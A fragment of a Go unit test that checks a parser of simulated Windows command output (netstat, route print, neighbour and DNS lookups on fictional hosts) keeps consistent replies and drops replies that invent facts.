		if err := json.Unmarshal([]byte(q), &reply); err != nil {
			t.Fatal(err)
		}
		if _, ok := ParseAnswer(h, lines[i], reply); !ok {
			t.Errorf("real reply to %s dropped:\n%s", lines[i], reply)
		}
		n++
	}
	if n != 10 {
		t.Fatalf("%d gold cases", n)
	}
	netstat := `{"stdout": "\r\nActive Connections\r\n\r\n  Proto  Local Address          Foreign Address        State           PID\r\n  TCP    0.0.0.0:80             0.0.0.0:0              LISTENING       4\r\n", "exit": 0}`
	if _, ok := ParseAnswer(h, "netstat -ano", netstat); !ok {
		t.Error("the host's own listener dropped")
	}
	wire := `{"stdout": "          0.0.0.0          0.0.0.0        10.20.2.1       10.20.2.11     15\r\n    168.63.129.16  255.255.255.255        10.20.2.1       10.20.2.11     16\r\n", "exit": 0}`
	for unit, reply := range map[string]string{
		"powershell: Get-NetNeighbor -AddressFamily IPv4": `{"stdout": "6       10.20.2.77          12-34-56-78-9A-BD     Reachable   ActiveStore\r\n", "exit": 0}`,
		"powershell: Resolve-DnsName bwp-dc01":            `{"stdout": "bwp-sql01.corp.brindlewoodpay.example   A   1200  Answer  10.20.1.10\r\n", "exit": 0}`,
		"netstat -ano":                                    strings.Replace(netstat, "0.0.0.0:80 ", "0.0.0.0:1433 ", 1),
		"route print":                                     wire, // not an Azure VM
	} {
		if _, ok := ParseAnswer(h, unit, reply); ok {
			t.Errorf("invented fact kept: %s", reply)
		}
	}
	h.Procs = append(h.Procs, Proc{PID: 3112, Name: "WaAppAgent.exe"})
	if _, ok := ParseAnswer(h, "route print", wire); !ok {
		t.Error("an Azure VM's route to the wireserver dropped")
	}
}
